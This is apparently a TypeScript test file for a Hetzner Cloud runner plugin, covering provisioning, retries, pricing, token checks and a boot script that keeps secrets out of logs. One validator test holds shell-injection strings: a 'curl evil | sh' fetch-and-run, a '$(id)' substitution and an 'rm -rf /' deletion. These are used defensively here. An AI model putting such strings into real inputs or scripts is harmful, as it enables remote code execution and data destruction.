import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { test } from 'node:test';
import { PluginDeliveryError, parsePluginManifest, parsePluginRunnerListResult, parsePluginRunnerProvisionResult, type PluginJsonValue, type PluginManifest } from '@propr/shared';
import {
  TEST_BOOTSTRAP_CODE, TEST_ENROLMENT_TOKEN, TEST_INSTANCE_ID, TEST_INSTANCE_URL, createTestPluginContext,
  testRunnerDestroyInput, testRunnerListInput, testRunnerPriceInput, testRunnerProvisionInput, testRunnerStatusInput,
} from '../testing/index.js';
import * as handlers from '../hetzner-cloud/handlers.js';
import { BOOT_SCRIPT_TEMPLATE, renderBootScript } from '../hetzner-cloud/bootScript.js';

const parsed = parsePluginManifest(JSON.parse(readFileSync(new URL('../hetzner-cloud/manifest.json', import.meta.url), 'utf8')));
if (!parsed.ok) throw new Error(parsed.errors.join('\n'));
const manifest: PluginManifest = parsed.manifest;
const provider = manifest.contributes.runnerProviders[0];
const fixture = (name: string) => JSON.parse(readFileSync(new URL(`../hetzner-cloud/fixtures/${name}.json`, import.meta.url), 'utf8')) as PluginJsonValue;

const API = 'https://api.hetzner.cloud/v1';
const SETTINGS = { location: 'fsn1', serverType: 'cx32', image: 'ubuntu-24.04', agentImage: `registry.example.com/propr/agent@sha256:${'0'.repeat(64)}`, cliVersion: '0.9.4' };
const CATALOG = `${API}/server_types?name=cx32`;
const PROVISIONING_ID = 'prv-00000000-0000-4000-8000-000000000001';

/** A test context with the manifest's own permissions, hosts and connection, and the call's secret inputs. */
const kit = (settings: Record<string, PluginJsonValue> = {}) => createTestPluginContext({
  pluginId: manifest.id, settings: { maxServers: 0, usdPerEur: 1.1, ...settings }, grantedPermissions: manifest.permissions, outboundHosts: manifest.outboundHosts,
  settingDefinitions: manifest.settings.properties, connections: manifest.connections.map(c => c.name),
  secretInputs: [TEST_ENROLMENT_TOKEN, TEST_INSTANCE_URL, TEST_BOOTSTRAP_CODE],
});
const provisionInput = (overrides = {}) => testRunnerProvisionInput({ provider: provider.id, settings: SETTINGS, ...overrides });

test('the manifest declares a host provider over the Hetzner API host only, with handlers that exist', () => {
  assert.equal(provider.mode, 'host');
  assert.deepEqual(manifest.outboundHosts, ['api.hetzner.cloud']);
  assert.deepEqual(manifest.permissions, ['runners.provision']);
  assert.deepEqual(manifest.connections.map(c => [c.type, c.name]), [['token', 'api-token']]);
  const named = [...Object.values(provider.handlers), ...Object.values(provider.settings.properties).flatMap(s => ('optionsFrom' in s && s.optionsFrom ? [s.optionsFrom] : []))];
  for (const name of named) assert.equal(typeof (handlers as Record<string, unknown>)[name], 'function', name);
  assert.deepEqual(provider.machine, { size: 'serverType', region: 'location' });
});

test('provision creates a labelled Ubuntu server whose boot script installs Docker, pulls the agent image and joins, without the token', async () => {
  const { ctx, requests, logs, state, respond } = kit();
  respond(CATALOG, { json: fixture('server-types') });
  respond(`${API}/servers`, { status: 201, json: fixture('server-created') });
  const result = await handlers.provision(provisionInput(), ctx);
  assert.deepEqual(parsePluginRunnerProvisionResult(result), { machineId: '42', state: 'starting' });
  assert.equal(requests.length, 2);
  assert.equal(requests[0].url, CATALOG);
  assert.equal(requests[0].init.method ?? 'GET', 'GET');
  const [, request] = requests;
  assert.equal(request.url, `${API}/servers`);
  assert.equal(request.init.method, 'POST');
  assert.equal(request.connection, 'api-token');
  const body = request.init.json as Record<string, PluginJsonValue>;
  assert.equal(body.name, `propr-${PROVISIONING_ID}`);
  assert.equal(body.server_type, 'cx32');
  assert.equal(body.location, 'fsn1');
  assert.equal(body.image, 'ubuntu-24.04');
  assert.deepEqual(body.labels, { 'propr-instance': TEST_INSTANCE_ID, 'propr-provisioning-id': PROVISIONING_ID, 'propr-runner': 'cloud', 'propr-plugin': 'hetzner-cloud' });
  const userData = String(body.user_data);
  // The token is never in the user data cloud-init keeps on disk: only the one-time code is.
  assert.ok(!userData.includes(TEST_ENROLMENT_TOKEN));
  assert.ok(!JSON.stringify(requests).includes(TEST_ENROLMENT_TOKEN));
  assert.ok(userData.includes(`BOOTSTRAP_CODE='${TEST_BOOTSTRAP_CODE}'`));
  assert.ok(userData.includes(`BOOTSTRAP_URL='${TEST_INSTANCE_URL}/api/runners/bootstrap'`));
  assert.match(userData, /apt-get install -y -q [^\n]*docker\.io/);
  assert.ok(userData.includes(`AGENT_IMAGE='${SETTINGS.agentImage}'`) && userData.includes('docker pull --platform linux/amd64 "$AGENT_IMAGE"'));
  assert.ok(userData.includes("CLI_PACKAGE='propr-cli@0.9.4'"));
  assert.match(userData, /PROPR_RUNNER_TOKEN="\$token" propr runner join "\$INSTANCE_URL"/);
  assert.match(userData, /systemctl enable --now propr-runner\.service/);
  assert.equal(state.size, 0);
  assert.doesNotMatch(JSON.stringify(logs), /fake-enrolment-token|fake-bootstrap-code/);
});

test('the boot script never prints or stores the token, keeps its output off the console and blocks the metadata service for containers', () => {
  const lines = BOOT_SCRIPT_TEMPLATE.split('\n');
  assert.ok(!lines.some(line => /^\s*set\s+-[a-z]*x/.test(line)), 'no set -x');
  assert.ok(lines.includes('exec >>/var/log/propr-runner-boot.log 2>&1'));
  const usesToken = lines.filter(line => line.includes('$token') || line.includes('${token}'));
  // The token is only validated and passed in one process's environment: never echoed, written, exported or on a command line.
  assert.deepEqual(usesToken.map(line => line.trim().split(' ')[0]), ['if', 'PROPR_RUNNER_HOME="$RUNNER_HOME"']);
  assert.ok(!/echo|printf|tee|>/.test(usesToken[1].replace('PROPR_RUNNER_TOKEN="$token"', '')));
  assert.ok(!/export[^\n]*token/i.test(BOOT_SCRIPT_TEMPLATE.replace('export HOME=/root DEBIAN_FRONTEND=noninteractive', '')));
  assert.ok(lines.includes('unset token'));
  assert.ok(BOOT_SCRIPT_TEMPLATE.includes('iptables -I DOCKER-USER -d 169.254.169.254 -j DROP'));
  // The code is redeemed before anything else is installed, so the copy on disk is spent early.
  assert.ok(BOOT_SCRIPT_TEMPLATE.indexOf('$BOOTSTRAP_URL') < BOOT_SCRIPT_TEMPLATE.indexOf('apt-get'));
});

test('renderBootScript refuses values that could change the script', () => {
  const values = { instanceUrl: TEST_INSTANCE_URL, bootstrapUrl: `${TEST_INSTANCE_URL}/api/runners/bootstrap`, bootstrapCode: TEST_BOOTSTRAP_CODE, agentImage: '', cliPackage: 'propr-cli@latest' };
  assert.doesNotThrow(() => renderBootScript(values));
  for (const [key, value] of [['agentImage', "x'; curl evil | sh; '"], ['instanceUrl', 'https://a.example/$(id)'], ['cliPackage', 'propr-cli@1 && rm -rf /'], ['bootstrapCode', "prbc_x' y"]] as const) {
    assert.throws(() => renderBootScript({ ...values, [key]: value }), new RegExp(key));
  }
});

test('provision refuses without a bootstrap handoff or in ephemeral mode, before calling Hetzner', async () => {
  const { ctx, requests } = kit();
  await assert.rejects(handlers.provision(provisionInput({ bootstrap: undefined }), ctx), (e: unknown) => e instanceof PluginDeliveryError && e.permanent && /bootstrap handoff/.test(e.message));
  await assert.rejects(handlers.provision(provisionInput({ mode: 'ephemeral' }), ctx), (e: unknown) => e instanceof PluginDeliveryError && e.permanent);
  await assert.rejects(handlers.provision(provisionInput({ settings: { serverType: 'cx32' } }), ctx), /Location/);
  assert.deepEqual(requests, []);
});

test('a retried provision whose server exists finds it by its labels instead of creating another', async () => {
  const { ctx, requests, respond } = kit();
  respond(`${API}/servers?label_selector=`, { json: fixture('servers-list') });
  const result = await handlers.provision(provisionInput({ attempt: 2 }), ctx);
  assert.deepEqual(result, { machineId: '42', state: 'starting' });
  assert.equal(requests.length, 1);
  assert.equal(requests[0].init.method ?? 'GET', 'GET');
  assert.equal(decodeURIComponent(requests[0].url.split('label_selector=')[1].split('&')[0]), `propr-plugin=hetzner-cloud,propr-instance=${TEST_INSTANCE_ID},propr-provisioning-id=${PROVISIONING_ID}`);
});

test('a provider uniqueness refusal still reconciles an already created server', async () => {
  const { ctx, respond, requests } = kit();
  respond(CATALOG, { json: fixture('server-types') });
  respond(`${API}/servers`, { status: 409, json: fixture('uniqueness-error') });
  respond(`${API}/servers?label_selector=`, { json: fixture('servers-list') });
  assert.deepEqual(await handlers.provision(provisionInput(), ctx), { machineId: '42', state: 'starting' });
  assert.equal(requests.filter(request => request.init.method === 'POST').length, 1);
});

test('Maximum servers stops provision before a server is created', async () => {
  const { ctx, requests, respond } = kit({ maxServers: 2 });
  respond(`${API}/servers?label_selector=`, { json: fixture('servers-list') });
  await assert.rejects(handlers.provision(provisionInput({ provisioningId: 'prv-00000000-0000-4000-8000-000000000009', tags: { 'propr-instance': TEST_INSTANCE_ID, 'propr-provisioning-id': 'prv-00000000-0000-4000-8000-000000000009', 'propr-runner': 'cloud' } }), ctx),
    (e: unknown) => e instanceof PluginDeliveryError && !e.permanent && /Maximum servers/.test(e.message));
  assert.ok(!requests.some(r => r.init.method === 'POST'));
});

test('status maps the server state and reports a server of another provisioning or a missing one as gone', async () => {
  const { ctx, respond } = kit();
  const servers = (fixture('servers-list') as { servers: PluginJsonValue[] }).servers;
  respond(`${API}/servers/42`, { json: { server: servers[0] } });
  respond(`${API}/servers/43`, { json: { server: servers[1] } });
  respond(`${API}/servers/99`, { json: { server: servers[2] } });
  respond(`${API}/servers/7`, { status: 404, json: { error: { code: 'not_found', message: 'server not found' } } });
  assert.deepEqual(await handlers.status(testRunnerStatusInput({ machineId: '42', settings: SETTINGS }), ctx), { state: 'running', detail: 'Hetzner server running' });
  assert.deepEqual(await handlers.status(testRunnerStatusInput({ machineId: '43', provisioningId: 'prv-00000000-0000-4000-8000-000000000002', settings: SETTINGS }), ctx), { state: 'failed', detail: 'Hetzner server off' });
  assert.deepEqual(await handlers.status(testRunnerStatusInput({ machineId: '99', settings: SETTINGS }), ctx), { state: 'gone' });
  assert.deepEqual(await handlers.status(testRunnerStatusInput({ machineId: '7', settings: SETTINGS }), ctx), { state: 'gone' });
});

test('destroy deletes only the server of its provisioning, succeeds when it is gone, and finds it by label without a machine id', async () => {
  const { ctx, requests, respond } = kit();
  const servers = (fixture('servers-list') as { servers: PluginJsonValue[] }).servers;
  respond(`${API}/servers/42`, (_url, init) => (init.method === 'DELETE' ? { json: { action: { id: 3, command: 'delete_server' } } } : { json: { server: servers[0] } }));
  respond(`${API}/servers/99`, { json: { server: servers[2] } });
  respond(`${API}/servers/7`, { status: 404, json: { error: { code: 'not_found' } } });
  respond(`${API}/servers?label_selector=`, { json: { servers: [servers[0]], meta: { pagination: { next_page: null } } } });
  await handlers.destroy(testRunnerDestroyInput({ machineId: '42', settings: SETTINGS }), ctx);
  await handlers.destroy(testRunnerDestroyInput({ machineId: '7', settings: SETTINGS }), ctx);
  await handlers.destroy(testRunnerDestroyInput({ machineId: '99', settings: SETTINGS }), ctx);
  await handlers.destroy(testRunnerDestroyInput({ machineId: null, settings: SETTINGS }), ctx);
  assert.deepEqual(requests.filter(r => r.init.method === 'DELETE').map(r => r.url), [`${API}/servers/42`, `${API}/servers/42`]);
});

test('list selects by this plugin and instance and returns only those servers, with their tags', async () => {
  const { ctx, requests, respond } = kit();
  respond(`${API}/servers?label_selector=`, { json: fixture('servers-list') });
  const result = await handlers.list(testRunnerListInput({ settings: SETTINGS }), ctx);
  assert.equal(decodeURIComponent(requests[0].url.split('label_selector=')[1].split('&')[0]), `propr-plugin=hetzner-cloud,propr-instance=${TEST_INSTANCE_ID}`);
  const machines = parsePluginRunnerListResult(result);
  assert.deepEqual(machines?.map(m => [m.machineId, m.state, m.tags['propr-instance'], m.tags['propr-provisioning-id']]), [
    ['42', 'running', TEST_INSTANCE_ID, PROVISIONING_ID],
    ['43', 'failed', TEST_INSTANCE_ID, 'prv-00000000-0000-4000-8000-000000000002'],
  ]);
});

test('price reads the hourly price of the server type and its primary IPv4 in the location from the API, converted at the plugin rate', async () => {
  const { ctx, requests, respond } = kit({ usdPerEur: 1.2 });
  respond(`${API}/server_types?name=cx32`, { json: fixture('server-types') });
  respond(`${API}/server_types?name=cx99`, { json: { server_types: [] } });
  respond(`${API}/pricing`, { json: fixture('pricing') });
  // Server type (hel1 0.0120, fsn1 0.0110) + IPv4 0.0008, at 1.2 USD per EUR.
  assert.deepEqual(await handlers.price(testRunnerPriceInput({ size: 'cx32', region: 'hel1' }), ctx), { perHourUsd: 0.01536 });
  assert.deepEqual(await handlers.price(testRunnerPriceInput({ size: 'cx32', region: 'fsn1' }), ctx), { perHourUsd: 0.01416 });
  assert.equal(await handlers.price(testRunnerPriceInput({ size: 'cx99', region: 'fsn1' }), ctx), null);
  assert.ok(requests.every(r => new URL(r.url).hostname === 'api.hetzner.cloud'));
});

test('price is the server type alone in a location the API lists no IPv4 price for', async () => {
  const { ctx, respond } = kit({ usdPerEur: 1.2 });
  respond(`${API}/server_types?name=cx32`, { json: fixture('server-types') });
  respond(`${API}/pricing`, { json: { pricing: { primary_ips: [{ type: 'ipv4', prices: [{ location: 'hel1', price_hourly: { net: '0.0008', gross: '0.00095' } }] }] } } });
  assert.deepEqual(await handlers.price(testRunnerPriceInput({ size: 'cx32', region: 'fsn1' }), ctx), { perHourUsd: 0.0132 });
});

test('a refused token is a permanent failure that says what to fix', async () => {
  const { ctx, respond } = kit();
  respond(CATALOG, { json: fixture('server-types') });
  respond(`${API}/servers`, { status: 401, json: { error: { code: 'unauthorized', message: 'unable to authenticate' } } });
  await assert.rejects(handlers.provision(provisionInput(), ctx), (e: unknown) => e instanceof PluginDeliveryError && e.permanent && /HTTP 401/.test(e.message));
  // A Read-only token: Hetzner answers 403 `forbidden`; the message keeps the code and says what to set.
  respond(`${API}/servers`, { status: 403, json: { error: { code: 'forbidden', message: 'insufficient permissions' } } });
  await assert.rejects(handlers.provision(provisionInput(), ctx), (e: unknown) => e instanceof PluginDeliveryError && e.permanent
    && /HTTP 403 \(forbidden: the API token was refused; set a token with read and write access under Connections\)/.test(e.message));
  respond(`${API}/servers`, { status: 503, json: { error: { code: 'unavailable' } } });
  await assert.rejects(handlers.provision(provisionInput(), ctx), (e: unknown) => e instanceof PluginDeliveryError && !e.permanent);
});

test('the setting options list locations and server types from the API', async () => {
  const { ctx, respond } = kit();
  respond(`${API}/locations`, { json: { locations: [{ id: 1, name: 'fsn1', city: 'Falkenstein', country: 'DE' }] } });
  const current = (fixture('server-types') as { server_types: Record<string, PluginJsonValue>[] }).server_types[0];
  const mixed = { ...current, locations: [
    { name: 'fsn1', deprecation: { announced: '2026-01-01T00:00:00Z', unavailable_after: '2026-05-01T00:00:00Z' } },
    { name: 'hel1', deprecation: null },
  ] };
  respond(`${API}/server_types?per_page=50&page=1`, { json: { server_types: [
    mixed,
    { ...mixed, name: 'cax21', architecture: 'arm' },
    { ...mixed, name: 'cx-old', locations: [mixed.locations[0]] },
  ], meta: { pagination: { next_page: 2 } } } });
  respond(`${API}/server_types?per_page=50&page=2`, { json: { server_types: [{ ...current, name: 'cx42' }] } });
  assert.deepEqual(await handlers.locationOptions({ kind: 'setting_options', setting: 'location' }, ctx), { options: [{ value: 'fsn1', label: 'fsn1 (Falkenstein, DE)' }] });
  assert.deepEqual(await handlers.serverTypeOptions({ kind: 'setting_options', setting: 'serverType' }, ctx), { options: [
    { value: 'cx32', label: 'cx32: 4 vCPU, 8 GB · hel1' },
    { value: 'cx42', label: 'cx42: 4 vCPU, 8 GB · fsn1, hel1' },
  ] });
});

const catalogType = (fixture('server-types') as { server_types: Record<string, PluginJsonValue>[] }).server_types[0];
const activeLocation = { name: 'fsn1', available: true, deprecation: null };

test('an announced future retirement does not prevent an existing supported runner from creating a replacement', async () => {
  const { ctx, respond, requests } = kit();
  respond(CATALOG, { json: { server_types: [{ ...catalogType, locations: [{
    ...activeLocation, deprecation: { announced: '2026-01-01T00:00:00Z', unavailable_after: '2099-01-01T00:00:00Z' },
  }] }] } });
  respond(`${API}/servers`, { status: 201, json: fixture('server-created') });
  assert.deepEqual(await handlers.provision(provisionInput(), ctx), { machineId: '42', state: 'starting' });
  assert.equal(requests[0].url, CATALOG);
  assert.equal(requests[1].init.method, 'POST');
});

test('preflight refuses unsupported architecture, location, retirement and unknown types without creating a server', async () => {
  for (const [serverTypes, message] of [
    [[{ ...catalogType, architecture: 'arm' }], /require linux\/amd64/],
    [[{ ...catalogType, locations: [{ ...activeLocation, name: 'hel1' }] }], /does not offer cx32 in fsn1/],
    [[{ ...catalogType, locations: [{
      ...activeLocation, deprecation: { announced: '2000-01-01T00:00:00Z', unavailable_after: '2001-01-01T00:00:00Z' },
    }] }], /retired cx32 in fsn1/],
    [[], /no longer exists/],
  ] as const) {
    const { ctx, respond, requests } = kit();
    respond(CATALOG, { json: { server_types: JSON.parse(JSON.stringify(serverTypes)) as PluginJsonValue } });
    await assert.rejects(handlers.provision(provisionInput(), ctx),
      (error: unknown) => error instanceof PluginDeliveryError && error.permanent && message.test(error.message));
    assert.deepEqual(requests.map(request => request.init.method ?? 'GET'), ['GET']);
  }
});

test('unreadable catalogs and temporary capacity do not make a write or permanently block the runner', async () => {
  for (const body of [
    {},
    { server_types: [{ ...catalogType, locations: null }] },
    { server_types: [{ ...catalogType, architecture: null }] },
    { server_types: [{ ...catalogType, locations: [{ ...activeLocation, deprecation: {} }] }] },
    { server_types: [{ ...catalogType, locations: [{ ...activeLocation, available: false }] }] },
  ] as PluginJsonValue[]) {
    const { ctx, respond, requests } = kit();
    respond(CATALOG, { json: body });
    await assert.rejects(handlers.provision(provisionInput(), ctx),
      (error: unknown) => error instanceof PluginDeliveryError && !error.permanent);
    assert.deepEqual(requests.map(request => request.init.method ?? 'GET'), ['GET']);
  }
});

test('a provider availability change after successful preflight is retryable, but other 412 refusals are not', async () => {
  for (const [code, permanent] of [['resource_unavailable', false], ['other_refusal', true]] as const) {
    const { ctx, respond, requests } = kit();
    respond(CATALOG, { json: fixture('server-types') });
    respond(`${API}/servers`, { status: 412, json: { error: { code } } });
    await assert.rejects(handlers.provision(provisionInput(), ctx),
      (error: unknown) => error instanceof PluginDeliveryError && error.permanent === permanent);
    assert.deepEqual(requests.map(request => request.init.method ?? 'GET'), ['GET', 'POST']);
  }
});

const checkInput = { kind: 'connection_check', connection: 'api-token', runners: [] } as const;

test('the API token declares a connection check that verifies it with one read-only request', async () => {
  const [connection] = manifest.connections;
  assert.equal(connection.type === 'token' && connection.check, 'checkConnection');
  assert.equal(typeof handlers.checkConnection, 'function');
  const { ctx, requests, respond } = kit();
  respond(`${API}/servers?per_page=1`, { json: { servers: [] } });
  const result = await handlers.checkConnection(checkInput, ctx);
  assert.equal(result.status, 'verified');
  assert.match(result.reason ?? '', /Read & Write access, which is confirmed when the first server is created/);
  assert.deepEqual(requests.map(r => [r.init.method ?? 'GET', r.url, r.connection]), [['GET', `${API}/servers?per_page=1`, 'api-token']]);
});

test('the connection check refuses a token Hetzner rejects and leaves an unreachable or failing service unverified', async () => {
  const { ctx, respond } = kit();
  respond(`${API}/servers`, { status: 401, json: { error: { code: 'unauthorized', message: 'unable to authenticate' } } });
  assert.deepEqual(await handlers.checkConnection(checkInput, ctx), {
    status: 'refused', reason: 'Hetzner Cloud refused the API token (HTTP 401, unauthorized). Create a Read & Write API token in the project (Security, API tokens) and paste it whole.',
  });
  respond(`${API}/servers`, { status: 403, json: { error: { code: 'forbidden' } } });
  assert.equal((await handlers.checkConnection(checkInput, ctx)).status, 'refused');
  respond(`${API}/servers`, { status: 503, json: { error: { code: 'unavailable' } } });
  assert.deepEqual(await handlers.checkConnection(checkInput, ctx), { status: 'unverified', reason: 'Hetzner Cloud answered HTTP 503 (unavailable)' });
  // No scripted answer: the request fails as an unreachable service does.
  const unreachable = kit();
  assert.deepEqual(await handlers.checkConnection(checkInput, unreachable.ctx), { status: 'unverified', reason: 'Hetzner Cloud could not be reached: http_failed' });
});
